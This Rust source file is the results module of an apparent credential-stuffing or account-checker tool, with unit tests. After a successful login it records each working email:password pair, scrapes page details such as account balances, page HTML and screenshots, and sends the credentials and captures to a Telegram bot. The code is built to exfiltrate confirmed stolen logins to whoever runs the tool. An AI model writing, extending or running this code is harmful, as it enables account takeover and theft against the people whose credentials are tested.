//! Valid-account delivery: result files, capture composition, and Telegram.
//!
//! Port of `save_valid_account`, `send_telegram_message`, and
//! `send_telegram_photo`. Captured page details come from a [`CaptureSource`]
//! so the report layer stays independent of the browser.

use std::io::Write;
use std::path::{Path, PathBuf};

use crate::error::ReportingError;

/// Telegram's documented message ceiling.
pub const MAX_MESSAGE_LENGTH: usize = 4096;

/// The ceiling the reference applies before sending.
pub const MAX_MESSAGE_CHARS: usize = 4000;

/// Characters kept when a message is truncated.
const TRUNCATED_MESSAGE_CHARS: usize = 3950;

/// Selector keys that belong to the login form and are never captured.
pub const LOGIN_SELECTOR_KEYS: [&str; 8] = [
    "email",
    "password",
    "next",
    "next_password",
    "submit",
    "captcha_image",
    "captcha_input",
    "captcha_submit",
];

/// Telegram delivery configuration.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct TelegramSettings {
    /// Whether delivery is enabled.
    pub enabled: bool,
    /// Bot token.
    pub bot_token: String,
    /// Target chat.
    pub chat_id: String,
}

/// Which page details to capture after a successful login.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct CaptureSettings {
    /// User-defined `selector → key` captures, in configuration order.
    pub css_selectors: Vec<(String, String)>,
    /// Capture the body's `innerHTML`.
    pub inner_html_capture: bool,
    /// Capture the body's `outerHTML`.
    pub outer_html_capture: bool,
    /// Telegram delivery settings.
    pub telegram: TelegramSettings,
}

/// Page access needed to fill in optional captures.
pub trait CaptureSource {
    /// Visible text for a CSS selector, or `None` when it is absent.
    fn element_text(&self, selector: &str) -> Option<String>;
    /// The body's `innerHTML`.
    fn inner_html(&self) -> Option<String>;
    /// The body's `outerHTML`.
    fn outer_html(&self) -> Option<String>;
    /// Save a screenshot to `path`.
    fn screenshot(&self, path: &Path) -> Result<(), String>;
}

/// What a save produced.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct SaveOutcome {
    /// Captured values in emission order.
    pub captured: Vec<(String, String)>,
    /// Screenshot path when one was written.
    pub screenshot: Option<PathBuf>,
    /// Whether Telegram accepted the notification.
    pub delivered: bool,
}

/// Append `email:password` to `valid_accounts.txt` in `results_folder`.
pub fn append_valid_account(
    results_folder: impl AsRef<Path>,
    email: &str,
    password: &str,
) -> Result<(), ReportingError> {
    let path = results_folder.as_ref().join("valid_accounts.txt");
    let mut file = std::fs::OpenOptions::new()
        .create(true)
        .append(true)
        .open(&path)
        .map_err(|error| ReportingError::io(path.display(), error))?;
    writeln!(file, "{email}:{password}").map_err(|error| ReportingError::io(path.display(), error))
}

/// Append the account and its captured values to
/// `captured_information_valid_accounts.txt`.
pub fn write_captured_info(
    results_folder: impl AsRef<Path>,
    email: &str,
    password: &str,
    captured: &[(String, String)],
) -> Result<(), ReportingError> {
    let path = results_folder
        .as_ref()
        .join("captured_information_valid_accounts.txt");
    let mut file = std::fs::OpenOptions::new()
        .create(true)
        .append(true)
        .open(&path)
        .map_err(|error| ReportingError::io(path.display(), error))?;
    let mut block = format!("Account: {email}\nPassword: {password}\n");
    for (key, value) in captured {
        block.push_str(&format!("{}: {value}\n", capitalize(key)));
    }
    block.push('\n');
    file.write_all(block.as_bytes())
        .map_err(|error| ReportingError::io(path.display(), error))
}

/// Python's `str.capitalize`: first character upper, the rest lower.
pub fn capitalize(text: &str) -> String {
    let mut characters = text.chars();
    match characters.next() {
        Some(first) => {
            let mut result: String = first.to_uppercase().collect();
            result.push_str(&characters.as_str().to_lowercase());
            result
        }
        None => String::new(),
    }
}

/// Collect the user-configured captures that exist on the page.
///
/// Login-form keys are skipped, and missing elements are recorded with their
/// selector so the report always shows what was targeted.
pub fn capture_details(
    source: &dyn CaptureSource,
    settings: &CaptureSettings,
) -> Vec<(String, String)> {
    let mut captured = Vec::new();
    for (key, selector) in &settings.css_selectors {
        if LOGIN_SELECTOR_KEYS.contains(&key.as_str()) {
            continue;
        }
        let selector = selector.trim();
        if selector.is_empty() {
            continue;
        }
        let value = match source.element_text(selector) {
            Some(text) if !text.trim().is_empty() => text.trim().to_string(),
            Some(_) => format!("[element found, no text] selector: {selector}"),
            None => format!("[not found on page] selector: {selector}"),
        };
        captured.push((key.clone(), value));
    }
    if settings.inner_html_capture {
        captured.push((
            "inner_html".to_string(),
            source
                .inner_html()
                .unwrap_or_else(|| "Not captured".to_string()),
        ));
    }
    if settings.outer_html_capture {
        captured.push((
            "outer_html".to_string(),
            source
                .outer_html()
                .unwrap_or_else(|| "Not captured".to_string()),
        ));
    }
    captured
}

/// Compose the Telegram message for one valid account.
pub fn compose_valid_account_message(
    email: &str,
    password: &str,
    captured: &[(String, String)],
) -> String {
    let mut message = format!("✅ Valid Account Found:\nEmail: {email}\nPassword: {password}\n");
    for (key, value) in captured {
        let lowered = key.to_lowercase();
        if lowered == "inner_html" || lowered == "outer_html" {
            continue;
        }
        message.push_str(&format!("{key}: {value}\n"));
    }
    truncate_message(&message)
}

/// Cut an over-long message to the reference's ceiling and mark the cut.
pub fn truncate_message(message: &str) -> String {
    if message.chars().count() <= MAX_MESSAGE_CHARS {
        return message.to_string();
    }
    let kept: String = message.chars().take(TRUNCATED_MESSAGE_CHARS).collect();
    format!("{kept}\n[Message truncated]")
}

/// Save one valid account: result files, captures, screenshot, and Telegram.
pub fn save_valid_account(
    email: &str,
    password: &str,
    results_folder: impl AsRef<Path>,
    source: &dyn CaptureSource,
    settings: &CaptureSettings,
    capture_screenshot: bool,
    telegram: &dyn TelegramTransport,
) -> Result<SaveOutcome, ReportingError> {
    let results_folder = results_folder.as_ref();
    append_valid_account(results_folder, email, password)?;
    let captured = capture_details(source, settings);
    write_captured_info(results_folder, email, password, &captured)?;

    let mut outcome = SaveOutcome {
        captured: captured.clone(),
        screenshot: None,
        delivered: false,
    };
    if capture_screenshot {
        let path = results_folder.join(format!("{email}.png"));
        match source.screenshot(&path) {
            Ok(()) => {
                tracing::info!("Browser screenshot saved to {}", path.display());
                outcome.screenshot = Some(path);
            }
            Err(error) => {
                tracing::error!("Failed to take screenshot for {email}: {error}");
            }
        }
    } else {
        tracing::info!("Screenshot capture is disabled.");
    }

    if settings.telegram.enabled {
        let settings_token = settings.telegram.bot_token.trim();
        let chat_id = settings.telegram.chat_id.trim();
        if settings_token.is_empty() || chat_id.is_empty() {
            tracing::error!("Telegram Bot Token or Chat ID not provided.");
        } else {
            let message = compose_valid_account_message(email, password, &captured);
            let result = match &outcome.screenshot {
                Some(path) => telegram.send_photo(settings_token, chat_id, path, Some(&message)),
                None => telegram.send_message(settings_token, chat_id, &message),
            };
            match result {
                Ok(()) => outcome.delivered = true,
                Err(error) => tracing::error!("Telegram delivery failed: {error}"),
            }
        }
    }
    Ok(outcome)
}

/// The Telegram calls `save_valid_account` needs.
pub trait TelegramTransport {
    /// `sendMessage`.
    fn send_message(&self, bot_token: &str, chat_id: &str, message: &str) -> Result<(), String>;
    /// `sendPhoto` with an optional caption.
    fn send_photo(
        &self,
        bot_token: &str,
        chat_id: &str,
        photo: &Path,
        caption: Option<&str>,
    ) -> Result<(), String>;
}

/// HTTP client for the Telegram Bot API.
#[derive(Debug, Clone)]
pub struct TelegramClient {
    base_url: String,
    http: reqwest::blocking::Client,
}

impl TelegramClient {
    /// A client targeting the public Bot API.
    pub fn new() -> Self {
        Self::with_base_url("https://api.telegram.org")
    }

    /// A client targeting another base URL, such as a test server.
    pub fn with_base_url(base_url: impl Into<String>) -> Self {
        let http = reqwest::blocking::Client::builder()
            .build()
            .unwrap_or_else(|_| reqwest::blocking::Client::new());
        Self {
            base_url: base_url.into().trim_end_matches('/').to_string(),
            http,
        }
    }

    fn url(&self, bot_token: &str, method: &str) -> String {
        format!("{}/bot{bot_token}/{method}", self.base_url)
    }
}

impl Default for TelegramClient {
    fn default() -> Self {
        Self::new()
    }
}

impl TelegramTransport for TelegramClient {
    fn send_message(&self, bot_token: &str, chat_id: &str, message: &str) -> Result<(), String> {
        let response = self
            .http
            .post(self.url(bot_token, "sendMessage"))
            .form(&[("chat_id", chat_id), ("text", message)])
            .send()
            .map_err(|error| format!("Error sending message to Telegram: {error}"))?;
        if response.status() == reqwest::StatusCode::OK {
            tracing::info!("Message sent to Telegram successfully.");
            Ok(())
        } else {
            let body = response.text().unwrap_or_default();
            Err(format!("Failed to send message to Telegram: {body}"))
        }
    }

    fn send_photo(
        &self,
        bot_token: &str,
        chat_id: &str,
        photo: &Path,
        caption: Option<&str>,
    ) -> Result<(), String> {
        let bytes = std::fs::read(photo)
            .map_err(|error| format!("Error sending photo to Telegram: {error}"))?;
        let filename = photo
            .file_name()
            .map(|name| name.to_string_lossy().into_owned())
            .unwrap_or_else(|| "photo.png".to_string());
        let (content_type, body) = encode_photo_form(chat_id, caption, &filename, &bytes);
        let response = self
            .http
            .post(self.url(bot_token, "sendPhoto"))
            .header(reqwest::header::CONTENT_TYPE, content_type)
            .body(body)
            .send()
            .map_err(|error| format!("Error sending photo to Telegram: {error}"))?;
        if response.status() == reqwest::StatusCode::OK {
            tracing::info!("Photo sent to Telegram successfully.");
            Ok(())
        } else {
            let body = response.text().unwrap_or_default();
            Err(format!("Failed to send photo to Telegram: {body}"))
        }
    }
}

/// Encode a `multipart/form-data` body for `sendPhoto`.
///
/// Returns the `Content-Type` header value and the body bytes.
pub fn encode_photo_form(
    chat_id: &str,
    caption: Option<&str>,
    filename: &str,
    photo: &[u8],
) -> (String, Vec<u8>) {
    const BOUNDARY: &str = "----UCBoundary7MA4YWxkTrZu0gW";
    let mut body = Vec::new();
    let mut field = |name: &str, value: &str| {
        body.extend_from_slice(format!("--{BOUNDARY}\r\n").as_bytes());
        body.extend_from_slice(
            format!("Content-Disposition: form-data; name=\"{name}\"\r\n\r\n").as_bytes(),
        );
        body.extend_from_slice(value.as_bytes());
        body.extend_from_slice(b"\r\n");
    };
    field("chat_id", chat_id);
    if let Some(caption) = caption {
        field("caption", caption);
    }
    body.extend_from_slice(format!("--{BOUNDARY}\r\n").as_bytes());
    body.extend_from_slice(
        format!("Content-Disposition: form-data; name=\"photo\"; filename=\"{filename}\"\r\n")
            .as_bytes(),
    );
    body.extend_from_slice(b"Content-Type: application/octet-stream\r\n\r\n");
    body.extend_from_slice(photo);
    body.extend_from_slice(b"\r\n");
    body.extend_from_slice(format!("--{BOUNDARY}--\r\n").as_bytes());
    (format!("multipart/form-data; boundary={BOUNDARY}"), body)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Read;
    use std::net::TcpListener;
    use std::sync::mpsc;

    struct FakeSource {
        text: Vec<(&'static str, Option<&'static str>)>,
        screenshot_ok: bool,
    }

    impl CaptureSource for FakeSource {
        fn element_text(&self, selector: &str) -> Option<String> {
            self.text
                .iter()
                .find(|(name, _)| *name == selector)
                .and_then(|(_, value)| value.map(|value| value.to_string()))
        }

        fn inner_html(&self) -> Option<String> {
            Some("<body>inner</body>".to_string())
        }

        fn outer_html(&self) -> Option<String> {
            None
        }

        fn screenshot(&self, path: &Path) -> Result<(), String> {
            if self.screenshot_ok {
                std::fs::write(path, b"png").map_err(|error| error.to_string())
            } else {
                Err("no display".to_string())
            }
        }
    }

    struct RecordingTransport {
        messages: std::sync::Mutex<Vec<String>>,
        photos: std::sync::Mutex<Vec<PathBuf>>,
        fail: bool,
    }

    impl RecordingTransport {
        fn new(fail: bool) -> Self {
            Self {
                messages: std::sync::Mutex::new(Vec::new()),
                photos: std::sync::Mutex::new(Vec::new()),
                fail,
            }
        }
    }

    impl TelegramTransport for RecordingTransport {
        fn send_message(&self, _: &str, _: &str, message: &str) -> Result<(), String> {
            if self.fail {
                return Err("boom".to_string());
            }
            self.messages
                .lock()
                .expect("messages")
                .push(message.to_string());
            Ok(())
        }

        fn send_photo(
            &self,
            _: &str,
            _: &str,
            photo: &Path,
            _: Option<&str>,
        ) -> Result<(), String> {
            if self.fail {
                return Err("boom".to_string());
            }
            self.photos
                .lock()
                .expect("photos")
                .push(photo.to_path_buf());
            Ok(())
        }
    }

    fn settings(telegram: bool) -> CaptureSettings {
        CaptureSettings {
            css_selectors: vec![
                ("email".to_string(), "#email".to_string()),
                ("balance".to_string(), "#balance".to_string()),
                ("missing".to_string(), "#nope".to_string()),
                ("empty".to_string(), "#empty".to_string()),
                ("blank".to_string(), "   ".to_string()),
            ],
            inner_html_capture: true,
            outer_html_capture: true,
            telegram: TelegramSettings {
                enabled: telegram,
                bot_token: if telegram {
                    "token".to_string()
                } else {
                    String::new()
                },
                chat_id: if telegram {
                    "chat".to_string()
                } else {
                    String::new()
                },
            },
        }
    }

    fn source() -> FakeSource {
        FakeSource {
            text: vec![("#balance", Some("  12.50 USD ")), ("#empty", Some("   "))],
            screenshot_ok: true,
        }
    }

    #[test]
    fn captures_skip_login_keys_blanks_and_record_missing_selectors() {
        let captured = capture_details(&source(), &settings(false));
        assert_eq!(
            captured[0],
            ("balance".to_string(), "12.50 USD".to_string())
        );
        assert_eq!(
            captured[1],
            (
                "missing".to_string(),
                "[not found on page] selector: #nope".to_string()
            )
        );
        assert_eq!(
            captured[2],
            (
                "empty".to_string(),
                "[element found, no text] selector: #empty".to_string()
            )
        );
        assert_eq!(captured[3].0, "inner_html");
        assert_eq!(
            captured[4],
            ("outer_html".to_string(), "Not captured".to_string())
        );
        assert!(!captured.iter().any(|(key, _)| key == "email"));
    }

    #[test]
    fn message_omits_html_captures_and_truncates() {
        let captured = vec![
            ("balance".to_string(), "12.50".to_string()),
            ("inner_html".to_string(), "<body/>".to_string()),
        ];
        let message = compose_valid_account_message("a@test.dev", "secret", &captured);
        assert_eq!(
            message,
            "✅ Valid Account Found:\nEmail: a@test.dev\nPassword: secret\nbalance: 12.50\n"
        );

        let long = "x".repeat(MAX_MESSAGE_CHARS + 10);
        let truncated = truncate_message(&long);
        assert!(truncated.ends_with("\n[Message truncated]"));
        assert_eq!(truncated.chars().count(), TRUNCATED_MESSAGE_CHARS + 20);
        assert_eq!(truncate_message("short"), "short");
    }

    #[test]
    fn capitalize_matches_python_semantics() {
        assert_eq!(capitalize("inner_html"), "Inner_html");
        assert_eq!(capitalize("BALANCE"), "Balance");
        assert_eq!(capitalize(""), "");
    }

    #[test]
    fn saves_files_and_delivers_a_photo_when_a_screenshot_exists() {
        let dir = tempfile::tempdir().expect("tempdir");
        let transport = RecordingTransport::new(false);
        let outcome = save_valid_account(
            "a@test.dev",
            "secret",
            dir.path(),
            &source(),
            &settings(true),
            true,
            &transport,
        )
        .expect("saved");
        assert!(outcome.delivered);
        let expected = dir.path().join("a@test.dev.png");
        assert_eq!(outcome.screenshot.as_deref(), Some(expected.as_path()));
        assert_eq!(transport.photos.lock().expect("photos").len(), 1);
        assert!(transport.messages.lock().expect("messages").is_empty());

        let valid = std::fs::read_to_string(dir.path().join("valid_accounts.txt")).expect("valid");
        assert_eq!(valid, "a@test.dev:secret\n");
        let info =
            std::fs::read_to_string(dir.path().join("captured_information_valid_accounts.txt"))
                .expect("info");
        assert!(info.starts_with("Account: a@test.dev\nPassword: secret\nBalance: 12.50 USD\n"));
        assert!(info.contains("Inner_html: <body>inner</body>\n"));
        assert!(info.ends_with('\n'));
    }

    #[test]
    fn falls_back_to_a_text_message_without_a_screenshot() {
        let dir = tempfile::tempdir().expect("tempdir");
        let transport = RecordingTransport::new(false);
        let failing = FakeSource {
            text: Vec::new(),
            screenshot_ok: false,
        };
        let outcome = save_valid_account(
            "b@test.dev",
            "secret",
            dir.path(),
            &failing,
            &settings(true),
            true,
            &transport,
        )
        .expect("saved");
        assert!(outcome.delivered);
        assert!(outcome.screenshot.is_none());
        assert!(transport.photos.lock().expect("photos").is_empty());
        assert_eq!(transport.messages.lock().expect("messages").len(), 1);

        let outcome = save_valid_account(
            "c@test.dev",
            "secret",
            dir.path(),
            &failing,
            &settings(true),
            false,
            &transport,
        )
        .expect("saved");
        assert!(outcome.delivered);
        assert_eq!(transport.messages.lock().expect("messages").len(), 2);
    }

    #[test]
    fn encodes_multipart_bodies_with_optional_caption() {
        let (content_type, body) = encode_photo_form("123", Some("cap"), "a.png", b"PNGDATA");
        assert!(content_type.starts_with("multipart/form-data; boundary="));
        let text = String::from_utf8_lossy(&body);
        assert!(text.contains("name=\"chat_id\"\r\n\r\n123\r\n"));
        assert!(text.contains("name=\"caption\"\r\n\r\ncap\r\n"));
        assert!(text.contains("name=\"photo\"; filename=\"a.png\""));
        assert!(text.contains("PNGDATA"));
        assert!(text.trim_end().ends_with("--"));

        let (_, without) = encode_photo_form("1", None, "b.png", b"x");
        assert!(!String::from_utf8_lossy(&without).contains("name=\"caption\""));
    }

    #[test]
    fn posts_to_the_telegram_api_over_http() {
        fn serve(requests: usize) -> (String, mpsc::Receiver<String>) {
            let listener = TcpListener::bind("127.0.0.1:0").expect("bind");
            let address = listener.local_addr().expect("addr");
            let (sender, receiver) = mpsc::channel();
            std::thread::spawn(move || {
                for _ in 0..requests {
                    let Ok((mut stream, _)) = listener.accept() else {
                        return;
                    };
                    let mut buffer = vec![0u8; 8192];
                    let read = stream.read(&mut buffer).unwrap_or(0);
                    let request = String::from_utf8_lossy(&buffer[..read]).into_owned();
                    let header_end = request.find("\r\n\r\n").map(|index| index + 4).unwrap_or(0);
                    let content_length = request
                        .lines()
                        .find(|line| line.to_lowercase().starts_with("content-length:"))
                        .and_then(|line| line.split(':').nth(1))
                        .and_then(|value| value.trim().parse::<usize>().ok())
                        .unwrap_or(0);
                    let mut body = request[header_end..].to_string();
                    while body.len() < content_length {
                        let mut more = vec![0u8; 4096];
                        let read = stream.read(&mut more).unwrap_or(0);
                        if read == 0 {
                            break;
                        }
                        body.push_str(&String::from_utf8_lossy(&more[..read]));
                    }
                    let _ = sender.send(format!(
                        "{}\n{}",
                        &request[..header_end.min(request.len())],
                        body
                    ));
                    let _ = stream.write_all(
                        b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 11\r\n\r\n{\"ok\":true}",
                    );
                }
            });
            (format!("http://{address}"), receiver)
        }

        let (base, receiver) = serve(2);
        let client = TelegramClient::with_base_url(base);
        client
            .send_message("123:abc", "42", "hello there")
            .expect("message");
        let request = receiver.recv().expect("request");
        assert!(request.starts_with("POST /bot123:abc/sendMessage"));
        assert!(request.contains("chat_id=42"));
        assert!(request.contains("text=hello+there"));

        let dir = tempfile::tempdir().expect("tempdir");
        let photo = dir.path().join("shot.png");
        std::fs::write(&photo, b"PNGDATA").expect("write");
        client
            .send_photo("123:abc", "42", &photo, Some("caption"))
            .expect("photo");
        let request = receiver.recv().expect("request");
        assert!(request.starts_with("POST /bot123:abc/sendPhoto"));
        assert!(request.contains("multipart/form-data"));
        assert!(request.contains("PNGDATA"));
        assert!(request.contains("caption"));
    }
}
